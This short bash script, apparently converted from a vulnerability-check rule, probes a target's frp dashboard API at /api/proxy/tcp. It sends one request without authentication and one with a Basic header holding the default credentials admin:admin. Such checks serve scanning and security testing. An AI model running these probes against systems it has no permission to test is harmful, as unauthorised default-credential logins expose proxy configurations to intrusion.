#!/bin/bash
# Converted from pocs\frp-dashboard-unauth.yml


echo "Using ./bin/httpie.exe to run rule defaultpassword0..."
./bin/httpie.exe GET "$1/api/proxy/tcp"

echo "Using ./bin/httpie.exe to run rule defaultpassword1..."
./bin/httpie.exe GET "$1/api/proxy/tcp" "Authorization:Basic YWRtaW46YWRtaW4="

echo "Using ./bin/httpie.exe to run rule unauth0..."
./bin/httpie.exe GET "$1/api/proxy/tcp"
